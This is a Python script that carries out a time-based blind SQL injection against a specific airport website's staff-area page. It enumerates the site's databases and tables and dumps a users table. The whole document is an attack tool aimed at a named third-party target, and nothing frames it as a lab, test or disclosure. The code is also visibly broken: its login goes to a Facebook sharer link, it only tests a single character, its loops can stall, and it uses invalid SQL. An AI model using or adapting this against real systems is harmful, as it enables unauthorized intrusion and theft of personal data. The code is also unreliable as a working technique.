
import requests
import string
import time

def extract_database():
    # Login first to get session
    session = requests.Session()
    session.post('https://www.facebook.com/sharer/sharer.php?u=https://www.aeroport-kinshasa.com/fr/espace_personnel_aeroport_kinshasa.php', 
                 data={"uname": "test", "pass": "test"})
    
    base_url = "https://www.aeroport-kinshasa.com/fr/espace_personnel_aeroport_kinshasa.php"
    
    # Step 1: Enumerate all databases
    db_names = []
    pos = 1
    while True:
        payload = f"' OR IF(SUBSTR((SELECT GROUP_CONCAT(SCHEMA_NAME) FROM INFORMATION_SCHEMA.SCHEMATA),{pos},1)=CHAR(95),SLEEP(5),0)-- -"
        start = time.time()
        r = session.post(base_url, data={"urname": payload, "ucc": "123-456", "update": "update"})
        duration = time.time() - start
        
        if duration > 4.5:  # SLEEP triggered
            db_names.append("_")
            pos += 1
        else:
            print(f"Databases: {''.join(db_names)}")
            if pos > 100:
                print("Database enum complete")
                break
    
    # Step 2: Enumerate all tables in target db
    tables = []
    pos = 1
    while True:
        payload = f"' OR IF(SUBSTR((SELECT GROUP_CONCAT(TABLE_NAME) FROM INFORMATION_SCHEMA.TABLES WHERE TABLE_SCHEMA='aeroportdb'),{pos},1)=CHAR(95),SLEEP(5),0)-- -"
        start = time.time()
        r = session.post(base_url, data={"urname": payload, "ucc": "123-456", "update": "update"})
        duration = time.time() - start
        
        if duration > 4.5:
            tables.append("_")
            pos += 1
        else:
            print(f"Tables: {''.join(tables)}")
            if pos > 100:
                print("Table enum complete")
                break
    
    # Step 3: Dump data from target table
    data = []
    pos = 1
    while True:
        payload = f"' OR IF(SUBSTR((SELECT GROUP_CONCAT(*) FROM aeroportdb.users),{pos},1)=CHAR(95),SLEEP(5),0)-- -"
        start = time.time()
        r = session.post(base_url, data={"urname": payload, "ucc": "123-456", "update": "update"})
        duration = time.time() - start
        
        if duration > 4.5:
            data.append("_")
            pos += 1
        else:
            print(f"Dumped data: {''.join(data)}")
            if pos > 1000:
                print("Complete database dump successful!")
                break
